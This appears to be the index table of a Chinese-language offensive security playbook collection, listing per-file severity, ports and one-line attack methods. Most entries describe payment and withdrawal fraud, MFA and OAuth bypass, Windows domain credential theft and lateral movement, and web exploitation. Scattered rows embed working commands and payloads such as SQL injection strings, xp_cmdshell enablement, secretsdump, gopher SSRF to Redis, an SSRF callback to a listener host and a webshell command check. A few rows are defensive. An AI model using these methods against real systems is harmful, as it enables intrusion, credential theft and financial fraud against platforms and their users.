| `lottery-prng-predictable.md` | critical | 9.1 | 80, 443 | 任意 | 历史期号统计 + 前端 JS 算法复现 |
| `lottery-prng-reverse.md` | critical | 8.4 | 80,443 | 通用 | 先判随机源（服务端 PRNG / 客户端算法 / 链上哈希）；PRNG 就收集输出反推状态，链上就算种子 |
| `marketplace-seller-abuse.md` | critical | 8.7 | 80,443 | 通用 | 平台对卖家的四道闸——入驻、上架、履约、结算——任一道能自己填，就能把平台当提款机 |
| `message-queue-abuse.md` | critical | 9.0 | 9092, 9093, 15672, 5672, 61616 | 通用 | kafka-topics --list 拿到主题名后再判消费权限与消息体是否带幂等键，RabbitMQ 则先试 guest/guest 进  |
| `mfa-bypass-matrix.md` | critical | 8.7 | 80,443 | 通用 | 二次验证只守住"新登录"这一跳，旧接口、恢复流程、设备记忆三处基本无人看管 |
| `mfa-enrollment-hijack.md` | critical | 8.9 | 80,443 | 通用 | 绕 MFA 最省力的不是猜码，是只凭一个登录态把受害者的第二因子换成攻击者手机 |
| `mini-program-and-h5-container-abuse.md` | critical | 9.1 | 80,443 | 通用 | 容器信一份离线的域名白名单，web-view 的 src 却由运行时参数拼出来——白名单与参数之间那道缝就是入口 |
| `model-supply-chain-abuse.md` | critical | 9.1 | 80,443 | 2026-11 | 模型文件本身是可执行代码的容器，加载那一刻就执行；推理服务则常年以默认口令挂在公网 |
| `mqtt-and-coap.md` | critical | 9.1 | 1883,8883,8083,8084,5683,5684 | 通用 | 1883 匿名连上先 `#` 全量订阅，再读 `$SYS` 拿 broker 规模，最后用 retained／遗嘱消息伪造设备状态或下发命令 |
| `mssql-xpcmdshell-runnable.md` | critical | 9.8 | 1433, 1434 | 2005 以上；`xp_cmdshell`  | impacket-mssqlclient sa:'<PASS>'@<TARGET> 进去后 enable_xp_cmdshell，再 xp_ |
| `multi-cloud-and-hybrid-abuse.md` | critical | 9.3 | 443,389,636,88,5985 | 通用 | 先画清信任边（谁能换谁的 token）与网络边（哪条私网直通），再从统一 IdP 与混合 AD 同步账号找一条从低权到高权的直线 |
| `multi-currency-wallet-abuse.md` | critical | 8.7 | 80,443 | 通用 | 少一条"子钱包独立记账"，一个币种的余额就能在另一个币种里花两次 |
| `multi-tenant-cross-site.md` | critical | 9.2 | 80, 443 | 任意 | 请求体或 Header 里的 tenantId / siteId / merchantId |
| `multi-tenant-isolation-abuse.md` | critical | 8.8 | 80,443 | 2026-11 | 租户在网关、令牌、数据层各判一次，取哪个值由代码路径决定——差异就是越权面 |
| `mysql-unauth-and-udf-runnable.md` | critical | 9.8 | 3306, 3307, 33060 | 5.5 以上通用；UDF 需 `plugin | mysql -h <TARGET> -uroot --password= -e "select version()" 能进就先看 secur |
| `nacos-and-config-center.md` | critical | 9.4 | 8848,9848,9849,7848,8080 | 通用 | 先试 nacos/nacos 与 User-Agent 绕过，再用默认 JWT 密钥伪造 token，最后按 namespace 枚举配置并 |
| `nextjs-middleware-bypass-cve-2025-29927.md` | critical | 9.1 | 80,443 | 见上；灰产站 2025–2026 大量 Ne | 请求头 `x-middleware-subrequest` 填充到递归上限（5 层）→ middleware 被跳过 → 后台路由裸奔 |
| `nezha-litellm-panel-cve.md` | critical | 9.0 | 80,443,8008,2083,6379 | Nezha ≤ 见 GHSA；LiteLLM | 灰产运维最爱用的"探针/网关/虚拟主机面板"是最软的一层——它们常在主站 WAF 之外单独暴露 |
| `nosql-search-exposure-2026.md` | critical | 9.0 | 9200,9300,27017,6379,9000,9001 | 通用 | 9200 `_cat/indices` 无认证 → 直接读全库；MongoDB 无认证 → 被勒索删除是常态；MinIO 匿名桶列举 |
| `nosqli-mongodb-matrix.md` | critical | 9.1 | 80,443,27017,9200,6379 | 通用 | 登录与列表接口把 JSON/表单直塞查询——先用 $ne 拿认证绕过，再用 $regex 逐字符还原字段，最后看 ES/Redis 拼接面 |
| `notification-template-ssti.md` | critical | 9.0 | 80, 443 | 任意 | 后台模板编辑 / 会员自定义通知标题 |
| `npm-scope-hijack.md` | critical | 8.7 | 443 | 通用 | 内部 scope 在公网没注册组织时，任何一次 `npm i @corp/x` 的回源回合都会把外部 tarball 装进带部署凭据的构建机 |
| `ntday-patch-window-2026.md` | critical | 9.0 | 80,443,445,3389 | 2026-10 补丁周期（2026-11-1 | 补丁发布后 0–14 天是 N-day 最高性价比窗口；灰产站打补丁普遍滞后数月，先按"组件指纹"定位未打补丁的资产 |
| `ntlm-relay-matrix.md` | critical | 9.3 | 445,139,389,636,80,443,1433,3268 | 通用（域环境，NTLM 未禁用） | 先扫三件套（SMB signing / LDAP signing + channel binding / HTTP EPA），再配强制认证源 |
| `oauth-attack-chain-matrix.md` | critical | 8.8 | 80,443 | 通用 | 第三方登录的薄弱点几乎都在"回调这一跳"——谁控制 code 的去向，谁就拿到账号 |
| `oauth-device-code-flow-abuse.md` | critical | 8.8 | 80,443 | 通用 | 设备码把「登录」拆成两半——受害者在自己的浏览器点同意，令牌却落进攻击者的轮询里 |
| `oauth-state-and-pkce-abuse.md` | critical | 9.1 | 80,443 | 通用 | state 只回显、PKCE 只查参数存在，两处一虚，别人的授权码就能落进受害者浏览器换成本人会话 |
| `onchain-reorg-credit.md` | critical | 8.7 | 80,443 | 通用 | 入账的唯一合法依据是"已经 finalized 的区块里那笔 tx"，不是"mempool 里看到了" |
| `operator-backend-weak-login.md` | critical | 9.1 | 80, 443, 8080, 8443 | 任意 | /admin /manage /agent /operator /backend 的登录接口 |
| `order-cancellation-abuse.md` | critical | 8.9 | 80,443 | 通用 | 支付后立刻 cancel 看钱退到哪，再核对库存/券是否回滚，最后对已关闭订单再拉起支付 |
| `order-status-tamper.md` | critical | 9.3 | 80, 443 | 任意 | /api/order/status  /api/recharge/confirm |
| `origin-ip-leak-waf-bypass.md` | critical | 9.0 | 80, 443, 8080 | 任意 | 子域/邮件头/证书历史/SSRF 泄露的 origin |
| `otp-relay-and-sms-gateway-abuse.md` | critical | 8.8 | 80,443 | 2026-11 | 中继无需破解验证码，让受害者在你的页面输入，再把真实验证码转给后端换会话即可 |
| `panel-bt-1panel.md` | critical | 9.2 | 8888, 888, 8443, 2087, 9999 | 任意（宝塔 6.x 默认口令与 7.x 弱口 | :8888/<随机入口> 或 :8888/login |
| `password-policy-and-reset-abuse.md` | critical | 8.4 | 80,443 | 通用 | 重置链接指向哪由 Host 头决定，token 绑不绑人由服务端决定——两者任一失守即是接管 |
| `password-reset-token-abuse.md` | critical | 9.1 | 80, 443 | 任意 | token = md5(uid) / 响应回显 / 不校验 uid |
| `payment-amount-tamper-runnable.md` | critical | 9.4 | 80,443 | 通用 | 用自己账号把 amount 换成 30 种畸形值各下一单，再用 jq 核对订单金额与账本入账额是否与请求一致 |
| `payment-callback-replay-runnable.md` | critical | 9.2 | 80,443 | 通用 | 把自己 1 元订单的合法回调报文用 python3 重放 N 次并并发双打，按余额增量与订单状态判幂等缺口 |
| `payment-channel-swap.md` | critical | 9.4 | 80, 443 | 任意 | /api/pay/create 的 channelId ／ merchantId ／ notifyUrl |
| `payment-gateway-integration-abuse.md` | critical | 9.0 | 80,443 | 通用 | 对接层的每个可写字段都是一次路由决策，密钥与回调域名是最先被放松的两处 |
| `payment-gateway-merchant-onboarding-abuse.md` | critical | 9.1 | 80,443 | 2026 在野 | 进件审过一份资料，同一套证件就能开出 N 个商户号，费率与账期写在请求体里 |
| `payment-link-reuse-abuse.md` | critical | 8.8 | 80,443 | 通用 | 链接只要能被打开两次，第一次是收款，第二次就是缺口 |
| `payment-notify-forgery.md` | critical | 9.1 | 80, 443 | 任意 | - 下单接口返回 payUrl / orderNo / amount / sign； |
| `payment-orchestration-abuse.md` | critical | 9.0 | 80,443 | 2026-11 | 编排层把一笔订单拆给多个通道，任何一处默认可信就是一个新的资金信任边界 |
| `payment-page-tampering.md` | critical | 9.1 | 80,443 | 通用 | 收银台只要有一个金额字段来自 URL 且签名不覆盖它，定价权就落在客户端 |
| `payment-param-tamper-matrix.md` | critical | 9.0 | 80,443 | 通用 | 同一语义的金额用 30+ 种表示法逐个试；哪种表示被后端"接受并变小"，就是缺口 |
| `payment-reconciliation-and-settlement-abuse.md` | critical | 8.9 | 80,443 | 2026 在野 | 渠道账单与本地账本每差一分钱，就有一条资金可以被挪用的缝 |
| `payment-refund-and-partial-capture.md` | critical | 9.1 | 80,443 | 通用 | 捕获三成却按全额释放授权，剩下的七成就是可以反复提取的额度 |
| `payment-retry-and-idempotency.md` | critical | 8.9 | 80,443 | 通用 | 一次成功 + N 次重试 = N 次入账，除非幂等键在入口就生效 |
| `payout-channel-and-mule-routing.md` | critical | 9.1 | 80,443 | 通用 | 代付链路的每一跳都在问"这笔钱给谁"，而白名单与收款人校验是这条链上最薄的一层 |
| `php-object-injection-practical.md` | critical | 9.1 | 80,443 | 通用 | 先找 unserialize 的入参（参数/Cookie/缓存），或任何能被 phar:// 触发的文件函数 |
| `preorder-and-flash-sale-abuse.md` | critical | 8.4 | 80,443 | 通用 | 库存扣在哪一层、令牌由谁发、限购按哪一维——三问定生死，前两问答错就是超卖 |
| `prepaid-card-balance-abuse.md` | critical | 9.2 | 80,443 | 通用 | 先看余额字段是否分本金/赠送，再改 storeId 与 cardNo 试归属，最后用负数充值与转账抽干 |
| `privacy-request-flow-abuse.md` | critical | 9.1 | 80,443 | 2026-11 | 隐私请求是唯一"合法批量取数"的入口，一旦身份校验可绕，它比任何越权接口都省事 |
| `push-and-deeplink-campaign-abuse.md` | critical | 8.8 | 80,443 | 通用 | 投放系统同时握着"发给谁"与"点了去哪"——鉴权只做在界面层时，一个接口就能全量群发并把用户带到任意站 |
| `race-condition-balance.md` | critical | 9.0 | 80, 443 | 任意 | 同一请求并发 20 次 ／ amount=-100 |
| `rag-authorization-poisoning.md` | critical | 8.5 | 80,443 | 2025–2026 | RAG 的授权常做在"检索后"而不是"检索时"——先看它检索到了谁的文档 |
| `ransomware-preparedness.md` | critical | 9.5 | 445,3389,22,443 | 2026-11 | 勒索的胜负在事前 90 天：可验证且对生产只追加的离线备份、四段隔离网络、写死拍板人的决策树、计时过的恢复演练；四项缺一即判"准备度未达标" |
| `redis-and-cache-abuse.md` | critical | 8.7 | 6379, 6380, 11211 | 通用 | 不用 KEYS，用 SCAN 按 login:*／session:*／token:*／config:* 分前缀枚举，TYPE/GET/TTL |
| `redis-protocol-and-lua-abuse.md` | critical | 9.2 | 6379,6380,26379 | 通用 | 先用 INFO 与 CONFIG GET 判命令面，再用 EVAL 只读脚本确认 Lua 能力，最后按 MODULE 与 REPLICAOF |
| `redis-session-forgery.md` | critical | 9.1 | 6379 | 任意 | Redis 里的 login/session/token 键 |
| `redis-unauth-runnable.md` | critical | 9.8 | 6379, 6380, 26379 | 3.0 以上全部；`MODULE LOAD` | redis-cli -h <TARGET> ping 回 PONG 即未授权，先 config get dir 定落点，再按 key／cro |
| `referral-and-invite-abuse-advanced.md` | critical | 8.7 | 80,443 | 通用 | 注册与绑定接口的 inviteCode／inviterId / 结算接口的 settleAt 组合，决定能否把别人的量记成自己的钱 |
| `referral-reward-settlement-abuse.md` | critical | 8.5 | 80,443 | 通用 | 推荐奖励 = 事件 × 规则 × 批次；事件能重复、规则能重算、批次能重跑，任一处松就是提款机 |
| `refund-reuse-and-inventory.md` | critical | 8.2 | 80,443 | 通用 | 退款时把"已交付"的资源放回可售池 → 同一份资源被卖两次 |
| `request-smuggling-client-side.md` | critical | 9.0 | 80,443 | 通用 | 不再需要控制 TCP——让受害者浏览器替你发一条"服务端读不完"的请求，残余字节就成了下一条请求的前缀 |
| `return-and-exchange-abuse.md` | critical | 8.4 | 80,443 | 通用 | 换货是"第二次交付"——原单、换货单、序列号三处任一处能错位，就同时拿到两份货 |
| `ruoyi-admin-unauth.md` | critical | 9.0 | 80, 443, 8080, 9090 | 4.x / 3.x / 二开变体 | 前端: 登录页标题/RuoYi 版权、"若依管理系统"、/index 里的 /prod-api/ 前缀 |
| `saas-multi-tenant-data-boundary.md` | critical | 8.7 | 80,443 | 通用 | 租户边界在网关、令牌、ORM 过滤器、搜索引擎四处各写一遍——只要一处能由请求方决定，数据就跨租户流动 |
| `saml-metadata-injection.md` | critical | 8.9 | 80,443 | 通用 | 断言签名再严，也只看"metadata 里那把证书"——谁改得了 metadata，谁就签得出任意身份 |
| `saml-xsw-attacks.md` | critical | 9.3 | 80,443 | 通用 | 截获一份合法 SAMLResponse，用 XSW 把签名元素与篡改断言错位，改 NameID 或角色后仍被 SP 接受 |
| `scheduled-task-injection.md` | critical | 9.1 | 80, 443, 8080 | 任意 | 任务执行内容 / cron 表达式可写 |
| `scim-and-provisioning-abuse.md` | critical | 8.6 | 80,443 | 通用 | SCIM 是一条"用机器身份批量改人"的通道，token 的租户归属与字段白名单是唯一闸门 |
| `search-engine-abuse.md` | critical | 8.8 | 9200,9201,9300,5601 | 通用 | 9200 的 `_cat` 只是旧角度；本篇按"脚本→写入→别名→快照→Kibana 代理"五面判能力，读用 `_search`，写只作判据 |
| `secrets-management-and-leak-prevention.md` | critical | 0.0 | 443,3306,6379,5432,9000 | 2026-11 | 先按"泄露后可换成多少钱／多少数据"给密钥分四级，再定存放与轮换周期，最后用四路扫描（仓库／前端／日志／镜像）证明没有裸密钥落地 |
| `secrets-scanning-and-remediation.md` | critical | 9.0 | — | 2026-11 | 扫描先保覆盖再谈精度——仓库含全历史、CI 日志与产物、前端 bundle 与 sourcemap、运行态与镜像四面全扫；命中后唯一判据是" |
| `sf-kameng-hashsalt-paysite.md` | critical | 9.4 | 80, 443 | v2000 / 更新日志 8.3.x / D | /ajax.php?act=query、/user/ajax.php?act=paysite、/api.php、/sf_ajax.php |
| `shiro-deser-runnable-chain.md` | critical | 9.8 | 80,443,8080,8443 | 1.0.0–1.2.4 硬编码默认 key； | `curl -sS -D - https://<TARGET>/` 看 `Set-Cookie: rememberMe=deleteMe`  |
| `signature-algorithm-attack-matrix.md` | critical | 9.0 | 80,443 | 通用 | 攻击面不在"密钥"，而在"服务端用哪个算法/哪段字节/哪个字段名来验" |
| `sms-code-reuse-and-bruteforce.md` | critical | 9.1 | 80, 443 | 任意 | 响应里带 code / 同码复用 / 4 位爆破 |
| `spring-actuator-exposure.md` | critical | 9.0 | 8080, 8443, 9090 | 任意（端点暴露且无鉴权） | /actuator                → 列出可用端点 |
| `spring-actuator-runnable.md` | critical | 9.8 | 8080, 8443, 9090 | 任意版本，只要 exposure.inclu | 先 GET /actuator 拿 _links，再按 env → heapdump → jolokia → gateway 逐端点 cur |
| `spring-cloud-config-abuse.md` | critical | 9.1 | 8888,8080,8443,9411 | 通用 | 先打 /{app}/{profile}/{label} 取 propertySources，再试 /encrypt 判加密 oracle，最 |
| `sql-injection-business-api.md` | critical | 9.8 | 80, 443 | 任意 | orderNo=1' AND SLEEP(5)-- |
| `sql-injection-runnable.md` | critical | 9.8 | 80,443 | 通用 | 先 `curl -s "<T>/api/item?id=1'"` 看报错或页面差异，再 `sqlmap -u "<T>/api/item?i |
| `sqli-union-runnable.md` | critical | 9.4 | 80,443 | 通用 | 先 `order by` 二分定列数，再 `union select 1,2,...-- -` 找回显位，最后 `group_concat` |
| `sqli-waf-bypass-matrix.md` | critical | 9.4 | 80,443,3306 | 通用 | 先定注入点与 DBMS，再按 WAF 关键词表逐类换形态（注释/大小写/编码/位置/分块），最后用耗时基线确认盲注 |
| `ssh-and-remote-admin-abuse.md` | critical | 9.2 | 22, 2222, 22022, 80, 443 | 通用 | 先从 Web 目录、备份包、镜像层里捞 id_rsa 与 config，再判 authorized_keys 可写、转发未禁、口令可复用 |
| `ssrf-deep-matrix.md` | critical | 9.1 | 80,443 | 通用 | 先证「能发起且会跟随」，再换协议与 IP 写法打内网；判据只有三种——回显、DNS 回连、稳定时延差 |
| `ssrf-gopher-redis-runnable.md` | critical | 9.6 | 80,443 | 通用 | `curl -s "<T>/api/fetch?url=gopher://127.0.0.1:6379/_PING"` 回 `+PONG`  |
| `ssrf-runnable.md` | critical | 9.1 | 80,443 | 通用 | `curl -s "<T>/api/fetch?url=http://<LHOST>:8000/x"` 看自己监听端是否收到请求，收到即回连 |
| `ssrf-to-cloud-metadata-deep.md` | critical | 9.3 | 80,443 | 通用 | 先用 169.254.169.254 与 100.100.100.200 两个地址判云，再按 401 头判 IMDSv2，最后拿角色名换临时 |
| `ssti-engine-matrix.md` | critical | 9.8 | 80, 443 | 通用 | 在公告 ／ 工单 ／ 报表 ／ 邮件模板里一次下发一种语法探针，按被求值的那一种定引擎，再走该引擎的 globals 链到命令执行 |
| `ssti-sandbox-escape.md` | critical | 9.1 | 80,443 | 通用 | 先用 {{7*'7'}} 与下划线属性探针区分「引擎」和「沙箱」，再走未被过滤的 globals 或回调型 filter 到命令执行 |
| `subscription-billing-and-dunning-abuse.md` | critical | 8.6 | 80,443 | 通用 | 试用与降级的边界（哪天算生效）、失败重试的幂等键、宽限期是否仍发权益，三点决定能不能长期白用 |
| `supply-chain-incident-response.md` | critical | 9.0 | 443,8081,5000 | 2026-11 | 供应链事件只用反向图：给定被投毒制品，30 分钟内列出引用它的服务与镜像；影响面靠制品轴 × 构建轴 × 运行轴三点交集，判"已执行"要拿出 |
| `support-and-refund-workflow-abuse.md` | critical | 8.8 | 80,443 | 通用 | 退款单的 status、approverId、amount 三个字段谁能改、在哪一步改，决定钱能不能不经过审批出门 |
| `tg-miniapp-payment-abuse.md` | critical | 9.1 | 80,443 | 2026-11 | Mini App 的身份靠 initData、订单靠 payload、到账靠 webhook——三处任一不绑，支付就能被凭空造出来 |
| `thinkphp-runnable-chains.md` | critical | 9.8 | 80, 443, 8080 | 5.0.5–5.0.23、5.1.0–5.1 | 先 GET /index.php?s=index/\think\app/invokefunction&function=phpinfo&va |
| `tomcat-ajp-and-put-runnable.md` | critical | 9.8 | 8009, 8080, 8443 | AJP 默认开启于 7.0.100／8.5. | nmap 先确认 8009 与 /manager/html 活着，AJP 用 ajpShooter 读 WEB-INF/web.xml，ma |
| `upload-getshell.md` | critical | 9.0 | 80, 443 | 任意 | - 上传点：头像、实名认证（KYC）证件、客服 IM 附件、活动海报、充值凭证截图； |
| `usdt-crime-paths-2026.md` | critical | 8.7 | 80,443 | 2025–2026 在野 | 先用链上浏览器验证"钱到底在不在"；再用多链跳转+DeFi 嵌套判断洗钱链路；假U/黑U/盗U 各有独立判据 |
| `usdt-otc-counterparty-risk.md` | critical | 8.5 | 80,443 | 2026-11 | OTC 的风险不在价格，在"这笔 U 的上一跳是谁"——地址标签与托管结构决定钱能不能落地 |
| `vpn-and-remote-access-abuse.md` | critical | 9.8 | 443,10443,8443,4443 | 通用（按各厂商 PSIRT 受影响区间） | 先指纹设备与固件，再判"穿越读配置/会话、认证绕过、MFA 缺失"三条路，判据是拿到可复用 VPN 会话或已认证后台 |
| `web-shell-ops-and-persistence.md` | critical | 9.3 | 80, 443, 8080, 22 | 通用 | 先判"落地文件／内存马／持久化项"三类载体，再按 access log、命令历史、临时文件三处痕迹定时间线，清理前先取证 |
| `web3-and-smart-contract-attack-surface.md` | critical | 9.1 | 443,8545,8546 | 通用（Solidity 0.6–0.8.x） | 合约面判据只有一条——能在 fork 上复现出余额变化的那笔 tx；前端面的判据是 RPC 被换成你的节点 |
| `weblogic-runnable-chains.md` | critical | 9.8 | 7001,7002 | 10.3.6.0–12.2.1.3 全中；1 | `printf 't3 12.2.1\nAS:255\nHL:19\nMS:10000000\n\n' \| nc -v <TARGET>  |
| `webshell-and-memory-shell-detection.md` | critical | 9.3 | 80,443,8080,8443,7001,1099 | 通用 | 按"文件马 → 容器注册项 → Agent 与类加载 → 线程栈"四层排查，每层只取只读证据，落地文件与内存注册项分开取证 |
| `webshell-runnable.md` | critical | 9.0 | 80,443,8080 | 通用 | `curl -s -X POST "<T>/uploads/x.php" -d 'c=id'` 回 `uid=` ＝ 落地马可用，再查内存马 |
| `windows-ad-cs-esc9-esc11.md` | critical | 9.1 | 135,49152-65535,80,443,389,636,88,445 | 通用（Windows Server 2016 | 先判模板是否缺 SID 安全扩展（ESC9）与 CA 的 ICPR 是否收未加密 RPC（ESC11），再按"改 UPN 申请证书"或"中继 |
| `windows-ad-lateral-matrix.md` | critical | 8.8 | 445,135,5985,5986,139,49152-65535 | 2026-11 | 先判手里是 hash 还是明文、目标开哪几个端口，再按"零落地／可远程调用／可起服务"三档选一条，判据是目标机回显命令输出 |
| `windows-credential-dumping-matrix.md` | critical | 8.8 | 445,135,3389,5985 | 2026-11 | 按权限从低到高逐层取：先看能否读 LSASS，再落 SAM／SECURITY，最后在 DC 上动 NTDS.dit；判据是拿到可过 PTH  |
| `windows-credential-runnable.md` | critical | 9.0 | 445,135,5985 | 通用（Windows 10／11／Serve | 本地管理员到手后 `impacket-secretsdump corp.local/admin:'Pass'@<TARGET>` 一次拉 S |
| `windows-domain-privilege-escalation.md` | critical | 9.1 | 88,389,445,5985,3268 | 通用（Windows Server 2012 | 用 BloodHound 把 ACL 边与委派边画成图，取"一条边一步到 Domain Admin 或目标主机 SYSTEM"的最短路径执行 |
| `windows-exchange-deep.md` | critical | 8.8 | 443,80,25,587,143,993,110,995,6001,6002,6003,6004 | 通用（按 build 号对应 CU） | 先判"匿名能到哪一步"，再判"认证后能用哪条委派"——四条协议面各有独立判据，命中任一条即可读信或发信 |
| `windows-hyperv-and-container.md` | critical | 9.0 | 445,5985,5986,2179,2375,2376,6443,10250 | 通用（Win Server 2016–202 | 先判账号是否在 Hyper-V Administrators／docker 管道 ACL 内，再判容器是 process 还是 hyperv |
| `windows-kerberos-attack-matrix.md` | critical | 9.1 | 88,389,636,3268,445 | 通用 | 三个变量——拿得到哪种密钥材料、能否自签票据、票能否落到目标服务；三点连线即等于域内权限 |
| `windows-lateral-runnable.md` | critical | 8.8 | 445,135,5985,5986,47001 | 通用（Windows Server 2016 | 拿到本地管理员 hash 后 `impacket-wmiexec -hashes :<NT_HASH> corp.local/admin@< |
| `windows-service-and-driver-abuse.md` | critical | 8.6 | 135,445,139,49152-65535 | 通用 | 服务面决定"能否以 SYSTEM 常驻"，驱动面决定"能否进内核摘掉观测"；判据分别是 7045／4697 落地与 CI 事件（3033／3 |
| `withdraw-approval-idor.md` | critical | 9.1 | 80, 443 | 任意 | 两形态二选一（Query/JSON），抓包为准 |
| `withdraw-approve-runnable.md` | critical | 9.3 | 80,443 | 通用 | 用普通会员 token 提交提现单后请求 POST /api/admin/withdraw/audit 把自己那单改成 pass，再改 ba |
| `withdraw-bankcard-swap.md` | critical | 9.3 | 80, 443 | 任意 | /api/withdraw/apply 的 bankId ／ cardNo ／ memberId |
| `withdrawal-review-automation-abuse.md` | critical | 8.9 | 80,443 | 通用 | 自动过审是一段 if，阈值和名单可改一分，出款闸门就松一寸 |
| `workload-identity-federation-abuse.md` | critical | 9.3 | 443 | 通用 | 读集群 OIDC provider 与角色信任策略、再看 SA 注解与谁能改它；判据是用自造主体换到目标云角色 |
| `ad-exchange-runnable.md` | high | 8.1 | 25,80,443,587,993,995,445,5985 | Exchange Server 2013／2 | `nxc smb <网段> --gen-relay-list` 拿中继池，再 `curl -sk https://<TARGET>/owa/ |
| `ad-recon-runnable.md` | high | 7.5 | 53,88,135,139,389,445,464,636,3268,3269,5985 | 通用（Windows Server 2008 | 445 一通就从 `nxc smb <网段>` 起手，用 `--shares --users --groups` 一次拿全域面 |
| `ad-sharepoint-and-onedrive-permissions.md` | high | 8.7 | 443,80 | 通用（SPO 订阅版；Server 2019 | 三条边界各判一次——继承是否断错、链接是否匿名可写、令牌范围是否过宽；任一条成立即等于绕开登录读走文件 |
| `ad-trust-and-forest-mapping.md` | high | 8.2 | 53,88,389,445,3268 | 2026-11 | 信任面先画图再判可达——方向、传递、过滤、认证策略四因子相乘才是真实边界 |
| `admin-ip-whitelist-bypass.md` | high | 8.4 | 80, 443 | 任意 | 403 页面 + 只允许 127.0.0.1/内网段 |
| `adversary-simulation-scenario.md` | high | 0.0 | 443,8080,22,445,3389,389,8443 | 2026-11 | 场景以"一条完整链"为单位，每步先写"应产生哪条遥测"，再写"应该成功"；判定用被看见的步数，不用打穿与否 |
| `affiliate-commission-settlement.md` | high | 7.9 | 80,443 | 通用 | 佣金 = 基数 × 费率，基数口径与冲正规则一旦松，结算批次就是提款机 |
| `affiliate-cookie-stuffing.md` | high | 7.6 | 80,443 | 2026 在野 | 归因只看 cookie 不看点击，就能在被塞的域上凭空长出佣金 |
| `affiliate-dashboard-and-report-abuse.md` | high | 7.7 | 80,443 | 2026-11 | 看板的每个数字都是"范围 × 口径"算出来的——范围可换、口径可调，报表就是可编辑的 |
| `affiliate-tier-and-rate-abuse.md` | high | 8.2 | 80,443 | 通用 | 佣金 = 层级费率 × 下级净亏；层级由谁定、费率从哪来，决定这条链能榨多深 |
| `ai-agent-permission-model.md` | high | 8.1 | 443,8080,3000,7860 | 2026-11 | Agent 的权限边界不在提示词里，只在服务端那一次「工具名 + 参数」校验上 |
| `ai-cost-and-rate-abuse.md` | high | 7.1 | 443,8080 | 2026-11 | 成本面永远三段——计量、配额、账务；任一段可绕，另外两段就是免费提款机 |
| `ai-customer-service-prompt-injection.md` | high | 8.0 | 80,443 | 2024–2026 | AI 客服与后台共用一套 RAG/工具 → 注入让它读别的租户文档或调后台接口 |
| `airport-client-config-abuse.md` | high | 7.4 | 80,443 | 2026-11 | 订阅返回的是"节点清单＋路由规则＋DNS"，客户端照单执行——模板若不白名单，配置就是注入面 |
| `airport-config-runnable.md` | high | 7.5 | 80,443 | 通用 | 拉自己订阅 → base64 -d → 按 vmess/ss/trojan 逐协议拆字段 → jq 落成 CSV 并统计落地与复用 |
| `airport-node-and-protocol-abuse.md` | high | 8.1 | 80,443 | 通用 | 订阅链接就是"节点清单＋账号凭据"，下发侧缺设备绑定与配额落地时，节点即公共出口 |
| `airport-panel-zero-cost-and-sub-token.md` | high | 7.5 | 80, 443 | 任意 | POST /user/order/save → /user/order/checkout；GET /client/subscribe?tok |
| `airport-sub-token-harvest-advanced.md` | high | 7.9 | 80,443 | 2026-11 | token 若是 md5(邮箱) 或短随机且不绑设备，一条订阅链接就能被无限分发、把节点与流量一起搬走 |
| `airport-sub-token-runnable.md` | high | 7.9 | 80,443 | 通用 | 带自己 token 打 /api/v1/user/info 校准字段，再 GET /sub/<token> 数节点，最后并发 20 次看限速 |
| `aliyun-cli-runnable-checks.md` | high | 8.5 | 443 | 通用 | AK 到手先 aliyun sts GetCallerIdentity 判主账号还是子账号，再 ram ListUsers／oss ls／e |
| `android-dynamic-frida-hook-runnable.md` | high | 7.0 | 27042 | 通用（frida 16.x／Android  | 起手 frida -U -f <PKG> -l find.js --no-pause，定位类名后换 hook.js 打参数与返回值 |
| `android-exported-component-deep.md` | high | 8.4 | — | 通用 | 导出组件本身不是洞，"外部输入进入内部动作"才是；四条二次跳转（Intent 转发／PendingIntent／Provider 路径／ta |
| `android-instrumentation-detection-bypass.md` | high | 7.0 | 27042,27043 | 通用（Android 7–16，frida  | 注入检测就四张表——端口、进程名、maps 里的模块名、以及 TracerPid；四张表都能改，真正难的是内联 hook 自检与服务端挑战 |
| `android-intent-and-exported-component-abuse.md` | high | 8.2 | — | 通用 | 判据只有一条——外部 App 能触发目标 App 的内部动作；adb 一条命令就能验，无需 root |
| `ansible-and-config-mgmt.md` | high | 8.8 | 22,80,443,8080 | 通用 | 先读 inventory 与 group_vars 里的明文口令和 vault 文件，再看 AWX／Semaphore 的凭据库与 job  |
| `api-batch-endpoint-abuse.md` | high | 8.0 | 80,443 | 通用 | 一个 HTTP 请求带 100 个子操作，鉴权只做在外层，内层每条的 `uid`／`accountId` 由请求体决定 |
| `api-contract-and-mock-server-abuse.md` | high | 8.1 | 80,443 | 通用 | Mock 与契约本是实现之前的草稿；草稿一旦公网可达，里面的测试身份、宽松校验与生产 fixture 就成了侧门 |
| `api-deprecation-and-sunset-abuse.md` | high | 7.6 | 80,443 | 通用 | 声明下线的接口往往只在新网关摘了路由，老域名、老前缀、老客户端分支仍在服务 |
| `api-discovery-leak-playbook.md` | high | 7.8 | 80,443 | 通用 | 先把"接口清单"做成资产，再按"能改数据/能拿钱/能提权"排序打——别从页面点 |
| `api-idor-bola.md` | high | 8.1 | 80, 443 | 任意 | 接口形如（抓包即可见）： |
| `api-mass-assignment-deep.md` | high | 8.1 | 80,443 | 通用 | 只要后端把请求体整体绑到实体或 `Model.update(body)`，字段名就是攻击面；先找"回读字段 ⊃ 提交字段"的接口 |
| `api-monetization-and-quota-abuse.md` | high | 7.6 | 80,443 | 通用 | 计费口径与限流口径常常不是同一个计数——两者之间的差就是免费算力 |
| `api-pagination-abuse.md` | high | 7.5 | 80,443 | 通用 | 分页参数就是一个没上锁的批量接口：把 `limit` 调到十万、把游标改一位、把 offset 打到尾部，一次请求换全表 |
| `api-rate-limit-distributed-bypass.md` | high | 7.4 | 80,443 | 通用 | 限流一旦"每台机器各自计数"，并发打满 N 个副本就是 N 倍配额；先测出计数发生在网关、服务还是库 |
| `api-replay-nonce-missing.md` | high | 8.2 | 80, 443 | 任意 | 充值/领奖/下注接口缺 nonce 校验 |
| `api-schema-drift.md` | high | 7.6 | 80,443 | 通用 | 文档写的是"应该"，实现跑的是"实际"；漂移差集里每多一个可写字段、每宽一档类型、每扩一个枚举值，就是一条未登记的攻击面 |
| `api-schema-runnable.md` | high | 7.5 | 80,443,8080,8443 | 通用（springfox 2.x→`/v2/ | 先 `for p in /v2/api-docs /v3/api-docs /doc.html ...` 逐个试，`200` 且正文含 `" |
| `api-scope-escalation.md` | high | 8.0 | 80,443 | 通用 | 授权端把 scope 当输入、资源端把签名当授权，两头一松，只读 token 就能读全量数据 |
